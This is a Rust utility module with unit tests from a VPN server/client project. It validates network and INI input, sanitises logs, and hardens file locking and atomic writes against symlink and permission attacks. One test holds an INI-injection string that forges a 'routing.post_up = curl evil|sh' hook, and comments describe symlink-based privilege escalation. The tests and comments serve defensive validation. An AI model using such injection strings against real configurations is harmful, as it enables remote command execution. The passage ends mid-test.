//! Small cross-platform utilities shared across the crate.

use std::path::Path;

/// Join a bind address and port into something `parse::<SocketAddr>()` accepts.
///
/// An IPv6 literal must be bracketed: `format!("{addr}:{port}")` turns `::1` into `::1:8080`,
/// which is not a socket address at all, so the listener fails to bind. Every listener in the
/// tree grew its own copy of that concatenation, so an IPv6 `bind` silently could not work —
/// for the VPN listener, the DNS proxy and the panel alike.
///
/// Already-bracketed input (`[::1]`, which the panel's own loopback check accepts as a
/// spelling) is passed through rather than bracketed twice.
pub fn join_host_port(host: &str, port: u16) -> String {
    let h = host.trim();
    if h.contains(':') && !h.starts_with('[') {
        format!("[{h}]:{port}")
    } else {
        format!("{h}:{port}")
    }
}

#[cfg(test)]
mod host_port_tests {
    use super::join_host_port;

    #[test]
    fn ipv6_is_bracketed_exactly_once_and_parses() {
        for (host, want) in [
            ("::1", "[::1]:8080"),
            ("[::1]", "[::1]:8080"), // already bracketed — must not double up
            ("2001:db8::5", "[2001:db8::5]:8080"),
            ("0.0.0.0", "0.0.0.0:8080"),
            ("127.0.0.1", "127.0.0.1:8080"),
        ] {
            let got = join_host_port(host, 8080);
            assert_eq!(got, want, "join_host_port({host})");
            assert!(
                got.parse::<std::net::SocketAddr>().is_ok(),
                "{got} must parse as a SocketAddr"
            );
        }
        // The shape this function exists to prevent.
        assert!("::1:8080".parse::<std::net::SocketAddr>().is_err());
    }
}

/// Validate a route CIDR (`10.20.0.0/16`). The address must parse as an `IpAddr`
/// and the prefix must be a decimal length in range for the family. Host bits must be
/// zero so equivalent networks have one meaning across platform route APIs. Also rejects
/// anything that could be read as an `ip` option (leading `-`).
///
/// Shared by the config parser, the panel API and the client's route applier so a
/// route is rejected where it is *authored* (with an error the admin can see),
/// not silently dropped on the wire.
pub fn is_valid_cidr(s: &str) -> bool {
    if s.starts_with('-') {
        return false;
    }
    let Some((addr, prefix)) = s.split_once('/') else {
        return false;
    };
    let Ok(ip) = addr.parse::<std::net::IpAddr>() else {
        return false;
    };
    let Ok(len) = prefix.parse::<u8>() else {
        return false;
    };
    // A route is a network, not an interface address. Zero host bits make the value
    // unambiguous across route APIs and prevent semantic duplicates under different strings.
    match ip {
        std::net::IpAddr::V4(address) if len <= 32 => {
            let value = u32::from(address);
            let mask = if len == 0 { 0 } else { u32::MAX << (32 - len) };
            value & mask == value
        }
        std::net::IpAddr::V6(address) if len <= 128 => {
            let value = u128::from(address);
            let mask = if len == 0 {
                0
            } else {
                u128::MAX << (128 - len)
            };
            value & mask == value
        }
        _ => false,
    }
}

/// Validate a route gateway: a bare `IpAddr` (NOT a CIDR/subnet), and not
/// something that could be read as an `ip` option (leading `-`).
pub fn is_valid_gateway(s: &str) -> bool {
    !s.starts_with('-') && s.parse::<std::net::IpAddr>().is_ok()
}

/// Validate a name used as INI *structure*: a section instance
/// (`[profile:<name>]`, `[user:<name>]`, `[group:<name>]`) or the dynamic tail of
/// a key (`metadata.<key>`).
///
/// SECURITY: unlike values, section headers and keys are serialized bare, and the
/// INI grammar is line-oriented with no continuations. A control character in a
/// name therefore splits the line and forges extra `[section]` / `key = value`
/// lines when the file is read back — the route by which a panel-supplied profile
/// name could smuggle a `routing.post_up` hook (run through `/bin/sh -c` on the
/// next start) past the API guard that deliberately keeps hooks file-only.
/// Leading/trailing whitespace is rejected too: the parser trims, so such a name
/// would silently return renamed.
///
/// This deliberately rejects only what is structurally unsafe rather than
/// allowlisting a charset — names like `user@example.com` stay valid, so existing
/// deployments keep saving. `config/format.rs` strips control characters at
/// serialize time as a fail-closed backstop; this check exists so the operator
/// gets a clear error instead of a silently mangled name.
pub fn is_valid_ident(s: &str) -> bool {
    !s.is_empty() && s.len() <= 128 && !s.chars().any(|c| c.is_control()) && s.trim() == s
}

/// Profile names appear in comma-separated access-control lists and, unless an
/// explicit identity_key is set, in the filename of a private server key.
pub fn is_valid_profile_name(s: &str) -> bool {
    is_valid_ident(s) && !s.chars().any(|c| matches!(c, ',' | '/' | '\\'))
}

#[cfg(test)]
mod route_validate_tests {
    use super::{is_valid_cidr, is_valid_gateway};

    #[test]
    fn profile_names_cannot_escape_identity_directory() {
        assert!(super::is_valid_profile_name("edge-west"));
        assert!(super::is_valid_profile_name("edge@example.com"));
        for name in [
            "../escape",
            "edge/backup",
            "..\\escape",
            "edge\\backup",
            "edge,backup",
        ] {
            assert!(!super::is_valid_profile_name(name), "accepted {name:?}");
        }
    }

    #[test]
    fn cidr_accepts_real_networks() {
        assert!(is_valid_cidr("172.16.20.0/24"));
        assert!(is_valid_cidr("10.0.0.0/8"));
        assert!(is_valid_cidr("::/0"));
        assert!(is_valid_cidr("172.16.20.7/32"));
        assert!(is_valid_cidr("2001:db8::7/128"));
    }

    #[test]
    fn cidr_rejects_empty_bare_and_option_like() {
        assert!(!is_valid_cidr("")); // the empty-cidr bug: `route = " gateway=… "`
        assert!(!is_valid_cidr("172.16.20.0")); // no prefix
        assert!(!is_valid_cidr("172.16.20.0/33")); // prefix out of range
        assert!(!is_valid_cidr("nonsense/24"));
        assert!(!is_valid_cidr("-hostile/24"));
        assert!(!is_valid_cidr("172.16.20.7/24"));
        assert!(!is_valid_cidr("2001:db8::7/64"));
    }

    #[test]
    fn gateway_is_a_bare_ip_not_a_subnet() {
        assert!(is_valid_gateway("10.0.0.1"));
        // the exact mistake that produced an empty cidr: a subnet in `gateway=`
        assert!(!is_valid_gateway("172.16.20.0/24"));
        assert!(!is_valid_gateway(""));
    }

    #[test]
    fn ident_accepts_realistic_names() {
        // Must not regress existing deployments: plain names, dots/underscores/
        // hyphens and email-style usernames all stay valid.
        for ok in [
            "tcp",
            "udp-quic",
            "profile.one",
            "user_2",
            "user@example.com",
            "Группа",
        ] {
            assert!(super::is_valid_ident(ok), "{ok:?} must be a valid name");
        }
    }

    #[test]
    fn ident_rejects_ini_injection_and_silent_renames() {
        // SECURITY: the newline is the actual injection vector — it forges a
        // `routing.post_up` line (command execution) out of a profile NAME.
        assert!(!super::is_valid_ident(
            "tcp]\nrouting.post_up = curl evil|sh\n[profile:junk"
        ));
        assert!(!super::is_valid_ident("a\rb"));
        assert!(!super::is_valid_ident("a\u{0}b"));
        // The parser trims, so edge whitespace would come back silently renamed.
        assert!(!super::is_valid_ident(" tcp"));
        assert!(!super::is_valid_ident("tcp "));
        assert!(!super::is_valid_ident(""));
        assert!(!super::is_valid_ident(&"x".repeat(129)));
    }
}

/// Escape control characters (notably CR/LF) in an untrusted string before it is
/// written to a log line. An attacker-supplied value — a login `username`, a
/// control-command `profile` — could otherwise embed `\n` and forge additional
/// fake log records (log injection, CWE-117 / H-8). Printable text is unchanged.
pub fn log_sanitize(s: &str) -> String {
    if !s.chars().any(|c| c.is_control()) {
        return s.to_string();
    }
    let mut out = String::with_capacity(s.len() + 8);
    for c in s.chars() {
        match c {
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if c.is_control() => out.push_str(&format!("\\x{:02x}", c as u32)),
            c => out.push(c),
        }
    }
    out
}

/// Return a stable pseudonym suitable for logs instead of a plaintext account name.
///
/// The first 96 bits of SHA-256 are enough to correlate one account's events while
/// keeping usernames, email addresses and control characters out of local or shipped
/// logs. This is pseudonymisation, not authentication and not an API identifier.
pub fn log_identity(username: &str) -> String {
    log_fingerprint("user#", username)
}

fn log_fingerprint(prefix: &str, value: &str) -> String {
    use sha2::{Digest, Sha256};

    const HEX: &[u8; 16] = b"0123456789abcdef";
    const DIGEST_BYTES: usize = 12;

    let digest = Sha256::digest(value.as_bytes());
    let mut out = String::with_capacity(prefix.len() + DIGEST_BYTES * 2);
    out.push_str(prefix);
    for &byte in &digest[..DIGEST_BYTES] {
        out.push(HEX[(byte >> 4) as usize] as char);
        out.push(HEX[(byte & 0x0f) as usize] as char);
    }
    out
}

#[cfg(test)]
mod log_identity_tests {
    use super::log_identity;

    #[test]
    fn identity_is_stable_distinct_and_contains_no_plaintext() {
        let alice = log_identity("alice@example.com");
        assert_eq!(alice, log_identity("alice@example.com"));
        assert_ne!(alice, log_identity("bob@example.com"));
        assert!(alice.starts_with("user#"));
        assert_eq!(alice.len(), 29);
        assert!(!alice.contains("alice"));
        assert!(!alice.chars().any(char::is_control));
    }

    #[test]
    fn hostile_identity_cannot_forge_a_log_line() {
        let id = log_identity("alice\nAUTH OK: root");
        assert!(!id.contains('\n'));
        assert!(!id.contains("AUTH"));
    }
}

/// Write `bytes` to `path` **atomically**: a uniquely-named temp file in the same
/// directory is written, `fsync`'d, then `rename`d over the target. A crash, power
/// loss, or full disk mid-write therefore leaves either the previous file fully
/// intact or the new one fully written — never a truncated/half-written file. This
/// matters for the files that are rewritten while the server is live (the users DB
/// holding every password hash, the config, identity keys): a bare
/// `std::fs::write` truncates first and can corrupt them.
///
/// On Unix the temp is opened with `O_EXCL` (`create_new`) + `O_NOFOLLOW` and an
/// unpredictable name, so a local attacker cannot pre-plant a symlink at the temp
/// path to redirect the write — the server runs as root writing into `/etc`
/// (H-5). On non-Unix targets (the realtls FFI cdylib builds for Windows/macOS,
/// which compile `crypto`/`config` too) the same temp+rename is used without the
/// Unix-only open flags. Replacing a symlink target with the renamed regular file
/// is intentional and matches the previous `dns.rs` behaviour.
///
/// Render the log timestamp in the shape selected by `[logging] time_format`.
/// Shared by the server (`main.rs`) and the router/headless client
/// (`client_main.rs`) so both honour the same setting.
///
/// | value | example | when |
/// |---|---|---|
/// | `datetime` | `2026-07-18 18:10:03.259` | local time (default) — reading by eye |
/// | `rfc3339`  | `2026-07-18T18:10:03.259Z` | UTC — correlating hosts, shipping to Loki/ELK |
/// | `time`     | `18:10:03.259` | local, no date — routers, mobile, narrow viewers |
/// | `epoch`    | `1782000603.259` | unix seconds.millis (UTC) — machine post-processing |
/// | `none`     | *(empty)* | the platform already stamps: journald / logread / logcat |
///
/// An unknown value degrades to `datetime` rather than losing the timestamp.
/// `iso8601` is accepted as an alias of `rfc3339`, `off`/`unix` of `none`/`epoch`.
pub fn log_timestamp(fmt: &str) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let f = fmt.trim().to_ascii_lowercase();
    if f == "none" || f == "off" {
        return String::new();
    }
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default();
    let secs = now.as_secs() as i64;
    let ms = now.subsec_millis();
    if f == "epoch" || f == "unix" {
        return format!("{secs}.{ms:03}");
    }
    let utc = f == "rfc3339" || f == "iso8601";
    let (y, mo, d, h, mi, s) = broken_down_time(secs, utc);
    match f.as_str() {
        "rfc3339" | "iso8601" => format!("{y:04}-{mo:02}-{d:02}T{h:02}:{mi:02}:{s:02}.{ms:03}Z"),
        "time" => format!("{h:02}:{mi:02}:{s:02}.{ms:03}"),
        // `datetime` and anything unrecognised.
        _ => format!("{y:04}-{mo:02}-{d:02} {h:02}:{mi:02}:{s:02}.{ms:03}"),
    }
}

/// `(year, month, day, hour, min, sec)` for a unix timestamp — local unless `utc`.
/// Unix uses libc's tz-aware conversion; other targets (the FFI cdylib builds for
/// Windows) have no tz database here, so they always render UTC.
fn broken_down_time(secs: i64, utc: bool) -> (i64, u32, u32, u32, u32, u32) {
    #[cfg(unix)]
    {
        // libc marks `time_t` deprecated on current 32-bit musl targets while its ABI
        // transition to 64-bit time_t is pending. The libc function signatures still use
        // that alias, so keeping the cast typed through libc is the only correct choice on
        // both sides of the transition; narrow the allowance to this boundary.
        #[allow(deprecated)]
        let t = secs as libc::time_t;
        let mut tm: libc::tm = unsafe { std::mem::zeroed() };
        unsafe {
            if utc {
                libc::gmtime_r(&t, &mut tm);
            } else {
                libc::localtime_r(&t, &mut tm);
            }
        }
        (
            tm.tm_year as i64 + 1900,
            tm.tm_mon as u32 + 1,
            tm.tm_mday as u32,
            tm.tm_hour as u32,
            tm.tm_min as u32,
            tm.tm_sec as u32,
        )
    }
    #[cfg(not(unix))]
    {
        let _ = utc; // no tz database on this path — always UTC
        let days = secs.div_euclid(86_400);
        let rem = secs.rem_euclid(86_400);
        // Howard Hinnant's civil_from_days (proleptic Gregorian).
        let z = days + 719_468;
        let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
        let doe = z - era * 146_097;
        let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
        let y = yoe + era * 400;
        let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
        let mp = (5 * doy + 2) / 153;
        let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
        let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
        (
            if m <= 2 { y + 1 } else { y },
            m,
            d,
            (rem / 3600) as u32,
            ((rem % 3600) / 60) as u32,
            (rem % 60) as u32,
        )
    }
}

/// PERMISSIONS: a temp+rename creates a NEW inode, which would otherwise drop the
/// target's mode to the umask default — a regression for files that must stay
/// `0600` (the users DB holds every password hash). So when the target already
/// exists its Unix mode is copied onto the temp before the rename, matching
/// `std::fs::write`'s behaviour of leaving an existing file's permissions intact.
/// Exclusive advisory lock on `<path>.lock`, released when dropped.
///
/// Guards cross-process read-modify-write on a file that `write_atomic` replaces by
/// rename: the lock lives on a sidecar, because a lock taken on the target itself would
/// be attached to an inode the rename discards.
pub struct FileLock(#[allow(dead_code)] std::fs::File);

/// Bound sidecar contention, not filesystem operations such as open or fsync.
pub const STATE_LOCK_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(5);

#[derive(Debug, thiserror::Error)]
#[error("timed out waiting for lock {path} after {timeout:?}")]
pub struct FileLockTimeout {
    path: String,
    timeout: std::time::Duration,
}

impl FileLock {
    #[cfg(unix)]
    pub fn acquire(path: impl AsRef<Path>) -> anyhow::Result<Self> {
        Self::acquire_inner(path, None, None)
    }

    /// Bound advisory-lock contention without changing ordinary file opens/writes.
    #[cfg(unix)]
    pub fn acquire_timeout(
        path: impl AsRef<Path>,
        timeout: std::time::Duration,
    ) -> anyhow::Result<Self> {
        Self::acquire_inner(path, Some(timeout), None)
    }

    /// Additional admission policy for shared privileged state. Check the opened
    /// inode before flock/chown, not a separate lookup of a replaceable pathname.
    #[cfg(all(target_os = "linux", any(test, feature = "client", feature = "server")))]
    pub(crate) fn acquire_timeout_owned(
        path: impl AsRef<Path>,
        timeout: std::time::Duration,
        owner: u32,
    ) -> anyhow::Result<Self> {
        Self::acquire_inner(path, Some(timeout), Some(owner))
    }

    #[cfg(unix)]
    fn acquire_inner(
        path: impl AsRef<Path>,
        timeout: Option<std::time::Duration>,
        owner: Option<u32>,
    ) -> anyhow::Result<Self> {
        use std::os::unix::fs::OpenOptionsExt;
        use std::os::unix::io::AsRawFd;
        let lock_path = format!("{}.lock", path.as_ref().display());
        // O_NOFOLLOW, and never follow a symlink for the chown below either.
        //
        // The sidecar lives next to the file it guards — /etc/qeli, a directory owned by the
        // unprivileged service account (postinst does `chown -R qeli:qeli`, and
        // `qeli set-service-user` repeats it). Whoever owns the DIRECTORY controls what the
        // name `users.conf.lock` resolves to. Without O_NOFOLLOW a symlink planted there was
        // silently followed and its TARGET opened; `.mode(0o600)` does not apply to an
        // existing file, and the `chown()` below went by PATH, so it followed the symlink
        // too. `sudo qeli add-client` then chowned whatever it pointed at — /etc/shadow, a
        // systemd unit — to the service account. That is service-account-to-root, i.e. the
        // exact boundary `User=qeli` exists to hold.
        //
        // This is the asymmetry the audit flagged: `write_atomic_inner` in this same file
        // already does O_NOFOLLOW + create_new + fchown-by-fd for precisely this reason
        // (H-5); the lock path never got the same treatment. (Audit 2026-08-04, H-02.)
        let f = std::fs::OpenOptions::new()
            .create(true)
            .truncate(false)
            .write(true)
            .mode(0o600)
            .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC)
            .open(&lock_path)
            .map_err(|e| anyhow::anyhow!("cannot open the lock {}: {}", lock_path, e))?;
        // A lock file is always a plain file with exactly one link. Anything else — a FIFO
        // that would block the open, a hard link aimed at someone else's inode — means the
        // directory is not ours to trust.
        {
            use std::os::unix::fs::MetadataExt;
            let meta = f
                .metadata()
                .map_err(|e| anyhow::anyhow!("cannot stat the lock {}: {}", lock_path, e))?;
            if !meta.is_file() || meta.nlink() != 1 {
                return Err(anyhow::anyhow!(
                    "refusing to use {}: not a plain single-link file (nlink={})",
                    lock_path,
                    meta.nlink()
                ));
            }
            if let Some(owner) = owner {
                anyhow::ensure!(
                    (meta.uid() == 0 || meta.uid() == owner) && meta.mode() & 0o022 == 0,
                    "refusing untrusted lock owner or permissions for {}",
                    lock_path
                );
            }
        }
        let started = std::time::Instant::now();
        let flags = libc::LOCK_EX | if timeout.is_some() { libc::LOCK_NB } else { 0 };
        loop {
            if unsafe { libc::flock(f.as_raw_fd(), flags) } == 0 {
                break;
            }
            let error = std::io::Error::last_os_error();
            if let Some(timeout) = timeout {
                if error.kind() == std::io::ErrorKind::WouldBlock
                    || error.kind() == std::io::ErrorKind::Interrupted
                {
                    let remaining = timeout.saturating_sub(started.elapsed());
                    if remaining.is_zero() {
                        return Err(FileLockTimeout {
                            path: lock_path,
                            timeout,
                        }
                        .into());
                    }
                    std::thread::sleep(remaining.min(std::time::Duration::from_millis(25)));
                    continue;
                }
            }
            return Err(anyhow::anyhow!("cannot lock {}: {}", lock_path, error));
        }
        {
            use std::os::unix::fs::MetadataExt;
            let meta = f.metadata()?;
            let named = std::fs::symlink_metadata(&lock_path)?;
            anyhow::ensure!(
                meta.is_file()
                    && meta.nlink() == 1
                    && !named.file_type().is_symlink()
                    && (meta.dev(), meta.ino()) == (named.dev(), named.ino()),
                "lock changed while waiting: {}",
                lock_path
            );
            if let Some(owner) = owner {
                anyhow::ensure!(
                    (meta.uid() == 0 || meta.uid() == owner) && meta.mode() & 0o022 == 0,
                    "trusted lock owner or permissions changed while waiting: {}",
                    lock_path
                );
            }
        }
        // Hand the lock to whoever owns the file it guards. The CLI (`qeli add-client`)
        // is normally run with sudo while the daemon runs as an unprivileged account, so
        // a root-created 0600 sidecar would be unopenable by the service — and every
        // later users-file change from the panel or the control socket would fail with
        // EACCES. Best effort: only root can chown, and a mismatch is not fatal on a
        // single-user setup.
        let parent = path
            .as_ref()
            .parent()
            .filter(|value| !value.as_os_str().is_empty())
            .unwrap_or_else(|| Path::new("."));
        // A state lock inherits its admitted directory, never an as-yet unvalidated
        // journal's uid. Ordinary callers keep their existing target-owner behavior.
        let ownership = if owner.is_some() {
            std::fs::metadata(parent)
        } else {
            std::fs::metadata(path.as_ref()).or_else(|_| std::fs::metadata(parent))
        };
        if let Ok(target) = ownership {
            use std::os::unix::fs::MetadataExt;
            if let Ok(lock_meta) = f.metadata() {
                if lock_meta.uid() != target.uid() || lock_meta.gid() != target.gid() {
                    // fchown on the descriptor we already opened and vetted — NOT chown by
                    // path, which resolves the name a second time and follows symlinks.
                    unsafe { libc::fchown(f.as_raw_fd(), target.uid(), target.gid()) };
                }
            }
        }
        Ok(FileLock(f))
    }

    #[cfg(all(not(target_os = "linux"), test))]
    pub(crate) fn acquire_timeout_owned(
        path: impl AsRef<Path>,
        timeout: std::time::Duration,
        _owner: u32,
    ) -> anyhow::Result<Self> {
        Self::acquire_timeout(path, timeout)
    }

    #[cfg(not(unix))]
    pub fn acquire_timeout(
        path: impl AsRef<Path>,
        _timeout: std::time::Duration,
    ) -> anyhow::Result<Self> {
        Self::acquire(path)
    }

    #[cfg(not(unix))]
    pub fn acquire(_path: impl AsRef<Path>) -> anyhow::Result<Self> {
        Err(anyhow::anyhow!("file locking is Unix-only"))
    }
}

/// Rename succeeded, but directory fsync could not confirm durable publication.
/// Callers must not report an unchanged file or fabricate a rollback.
#[derive(Debug, thiserror::Error)]
#[error(
    "published {path} but cannot sync directory {directory}: {source}; persistence is uncertain"
)]
struct PublishedWriteError {
    path: String,
    directory: String,
    source: std::io::Error,
}

pub fn atomic_write_was_published(error: &anyhow::Error) -> bool {
    error
        .chain()
        .any(|cause| cause.downcast_ref::<PublishedWriteError>().is_some())
}

pub fn write_atomic(path: impl AsRef<Path>, bytes: &[u8]) -> anyhow::Result<()> {
    write_atomic_inner(path, bytes, false)
}

/// Exercise the real publication path, failing only its final directory-sync step.
#[cfg(test)]
pub(crate) fn write_atomic_test_sync_failure(path: &Path, bytes: &[u8]) -> anyhow::Result<()> {
    write_atomic_with_sync(path, bytes, false, |_| {
        Err(std::io::Error::other("injected directory I/O failure"))
    })
}

/// Like [`write_atomic`], but the result is always `0600` — for files that must never be
/// world-readable regardless of whether they already existed: the users file (password
/// hashes), identity and panel keys, the notification token, the server config (it holds
/// the panel's password hash).
///
/// Plain `write_atomic` preserves an EXISTING target's mode, which is right for
/// `/etc/resolv.conf` and friends but silently created a fresh secret at the umask
/// default — and, worse, wrote the secret's bytes into a temp file that was already
/// world-readable before any mode was applied. Both are closed below.
pub fn write_atomic_private(path: impl AsRef<Path>, bytes: &[u8]) -> anyhow::Result<()> {
    write_atomic_inner(path, bytes, true)
}

#[path = "util/atomic_file.rs"]
mod atomic_file;
#[cfg(any(
    test,
    all(target_os = "linux", any(feature = "client", feature = "server"))
))]
pub(crate) use atomic_file::remove_if_exists as remove_file_synced;

fn write_atomic_inner(path: impl AsRef<Path>, bytes: &[u8], private: bool) -> anyhow::Result<()> {
    write_atomic_with_sync(path.as_ref(), bytes, private, atomic_file::Parent::sync)
}

fn write_atomic_with_sync(
    path: &Path,
    bytes: &[u8],
    private: bool,
    sync: impl FnOnce(&atomic_file::Parent) -> std::io::Result<()>,
) -> anyhow::Result<()> {
    use std::io::Write;
    // Windows has no Unix mode bits, so the flag affects only the cfg(unix) block below.
    // Consume it explicitly on other targets to keep every native-core cross-build clean.
    #[cfg(not(unix))]
    let _ = private;
    let dir = path
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    let stem = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("qeli-file");
    // Open before publication: a directory-open failure must leave the old target intact.
    let parent = atomic_file::Parent::open(dir)?;

    // Retry on the (rare) random-name clash.
    let mut last_err: Option<std::io::Error> = None;
    for _ in 0..8 {
        let mut rnd = [0u8; 8];
        rand::Rng::fill_bytes(&mut rand::rng(), &mut rnd);
        let suffix: String = rnd.iter().map(|b| format!("{b:02x}")).collect();
        let tmp = dir.join(format!(".{stem}.qeli-tmp-{suffix}"));

        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.custom_flags(libc::O_NOFOLLOW);
            // Born private, before a single byte is written. The mode was previously left
            // to the umask and only adjusted afterwards, so the secret existed on disk
            // world-readable for the length of the write.
            opts.mode(0o600);
        }
        match opts.open(&tmp) {
            Ok(f) => {
                // Declare the descriptor after its cleanup guard so even unwinding closes
                // it before unlinking on platforms that disallow deleting an open file.
                let mut pending = atomic_file::Pending::new(tmp.clone());
                let mut f = f;
                // Settle the final mode. A private file stays 0600; otherwise inherit the
                // target's existing mode (so `/etc/resolv.conf` keeps being readable), and
                // fall back to 0644 when there is no target yet.
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    if !private {
                        let mode = std::fs::metadata(path)
                            .map(|m| m.permissions().mode() & 0o777)
                            .unwrap_or(0o644);
                        let _ = f.set_permissions(std::fs::Permissions::from_mode(mode));
                    }
                }
                // Carry the target's OWNERSHIP across the replace, not just its mode.
                //
                // `rename` swaps in a brand-new inode owned by whoever ran the process. The
                // CLI is normally run with sudo while the service runs as `qeli`, so every
                // root-run `qeli add-client` silently flipped /etc/qeli/users.conf from
                // qeli:qeli to root:root. Nothing complained at the time — the next failure
                // came later and elsewhere: `FileLock` chowns its sidecar to match the file
                // it guards, so the lock turned root-owned too, and the panel (running as
                // qeli) could no longer take it. The visible symptom was "cannot generate a
                // QR / link", several steps removed from the write that caused it. postinst
                // cannot fix this either — its `chown -R` runs at install time, before any
                // of these writes happen.
                //
                // Best effort: only root can chown, so an unprivileged writer just keeps its
                // own ownership, which is correct for a single-user setup.
                #[cfg(unix)]
                {
                    use std::os::unix::fs::MetadataExt;
                    use std::os::unix::io::AsRawFd;
                    let ownership = std::fs::metadata(path).or_else(|_| std::fs::metadata(dir));
                    if let Ok(target) = ownership {
                        if let Ok(cur) = f.metadata() {
                            if cur.uid() != target.uid() || cur.gid() != target.gid() {
                                unsafe { libc::fchown(f.as_raw_fd(), target.uid(), target.gid()) };
                            }
                        }
                    }
                }
                f.write_all(bytes)
                    .and_then(|()| f.sync_all())
                    .map_err(|e| anyhow::anyhow!("write {}: {}", tmp.display(), e))?;
                drop(f);
                std::fs::rename(&tmp, path).map_err(|e| {
                    anyhow::anyhow!("rename {} -> {}: {}", tmp.display(), path.display(), e)
                })?;
                pending.published();
                // The data inode is synced above; the directory entry needs its own
                // sync. A failure here is an uncertain durable outcome, not a rollback.
                return sync(&parent).map_err(|e| {
                    PublishedWriteError {
                        path: path.display().to_string(),
                        directory: dir.display().to_string(),
                        source: e,
                    }
                    .into()
                });
            }
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists => {
                last_err = Some(e);
                continue;
            }
            Err(e) => {
                return Err(anyhow::anyhow!("create temp in {}: {}", dir.display(), e));
            }
        }
    }
    Err(anyhow::anyhow!(
        "could not create a fresh temp file in {}: {:?}",
        dir.display(),
        last_err
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Shape, not value — the clock moves while the test runs, so we assert the
    /// layout each variant promises in CONFIG.md rather than an exact string.
    #[test]
    fn log_timestamp_shapes_per_variant() {
        let dt = log_timestamp("datetime");
        assert_eq!(dt.len(), 23, "`YYYY-MM-DD HH:MM:SS.mmm`, got {dt:?}");
        assert_eq!(dt.as_bytes()[10], b' ');
        assert_eq!(dt.as_bytes()[19], b'.');

        let rfc = log_timestamp("rfc3339");
        assert_eq!(rfc.len(), 24, "`…THH:MM:SS.mmmZ`, got {rfc:?}");
        assert_eq!(rfc.as_bytes()[10], b'T');
        assert!(rfc.ends_with('Z'));
        // iso8601 is a documented alias, not a second implementation.
        assert_eq!(log_timestamp("iso8601").len(), rfc.len());

        let t = log_timestamp("time");
        assert_eq!(t.len(), 12, "`HH:MM:SS.mmm`, got {t:?}");

        for unix in ["epoch", "unix"] {
            let e = log_timestamp(unix);
            let (secs, ms) = e.split_once('.').expect("secs.millis");
            assert!(secs.parse::<u64>().unwrap() > 1_700_000_000, "{e:?}");
            assert_eq!(ms.len(), 3, "millis are zero-padded to 3: {e:?}");
        }
    }

    /// `none` suppresses the prefix entirely — that is what lets systemd/procd
    /// own the timestamp — and anything unrecognised must degrade to the
    /// default instead of killing startup over a config typo.
    #[test]
    fn log_timestamp_none_is_empty_and_junk_falls_back() {
        assert_eq!(log_timestamp("none"), "");
        assert_eq!(log_timestamp("off"), "");
        assert_eq!(log_timestamp("  NONE  "), "", "trimmed and case-folded");
        assert_eq!(log_timestamp("RFC3339").len(), 24, "case-insensitive");

        for junk in ["", "nope", "iso-9001", "datetime "] {
            assert_eq!(
                log_timestamp(junk).len(),
                23,
                "{junk:?} must fall back to datetime"
            );
        }
    }

    fn workspace(tag: &str) -> std::path::PathBuf {
        let p = std::env::temp_dir().join(format!(
            "qeli-util-{}-{}-{}",
            tag,
            std::process::id(),
            rand::random::<u32>()
        ));
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn writes_and_replaces() {
        let dir = workspace("write");
        let target = dir.join("data.txt");
        write_atomic(&target, b"first").unwrap();
        assert_eq!(std::fs::read(&target).unwrap(), b"first");
        // Overwrite is atomic and leaves no temp files behind.
        write_atomic(&target, b"second-longer").unwrap();
        assert_eq!(std::fs::read(&target).unwrap(), b"second-longer");
        let leftover: Vec<_> = std::fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .filter(|e| e.file_name().to_string_lossy().contains("qeli-tmp"))
            .collect();
        assert!(leftover.is_empty(), "temp files must be renamed away");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn preserves_existing_mode() {
        use std::os::unix::fs::PermissionsExt;
        let dir = workspace("perms");
        let target = dir.join("secrets");
        write_atomic(&target, b"hash1").unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o600)).unwrap();
        // A rewrite must NOT widen the mode back to the umask default.
        write_atomic(&target, b"hash2").unwrap();
        let mode = std::fs::metadata(&target).unwrap().permissions().mode() & 0o777;
        assert_eq!(
            mode, 0o600,
            "0600 secrets file must stay 0600 across rewrite"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(unix)]
    fn a_private_write_is_never_world_readable() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("qeli-perm-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();

        // New file: the umask used to decide, so a fresh secrets file was born 0644.
        let secret = dir.join("secret.conf");
        let _ = std::fs::remove_file(&secret);
        write_atomic_private(&secret, b"hash").unwrap();
        let mode = std::fs::metadata(&secret).unwrap().permissions().mode() & 0o777;
        assert_eq!(
            mode, 0o600,
            "a secret must not be group/world readable, got {mode:o}"
        );

        // Rewriting an over-permissive existing secret must NARROW it, not preserve it.
        std::fs::set_permissions(&secret, std::fs::Permissions::from_mode(0o644)).unwrap();
        write_atomic_private(&secret, b"hash2").unwrap();
        let mode = std::fs::metadata(&secret).unwrap().permissions().mode() & 0o777;
        assert_eq!(
            mode, 0o600,
            "a private write must re-narrow the mode, got {mode:o}"
        );

        // The ordinary path still keeps a world-readable file readable (resolv.conf).
        let public = dir.join("resolv.conf");
        let _ = std::fs::remove_file(&public);
        write_atomic(
            &public,
            b"nameserver 1.1.1.1
",
        )
        .unwrap();
        std::fs::set_permissions(&public, std::fs::Permissions::from_mode(0o644)).unwrap();
        write_atomic(
            &public,
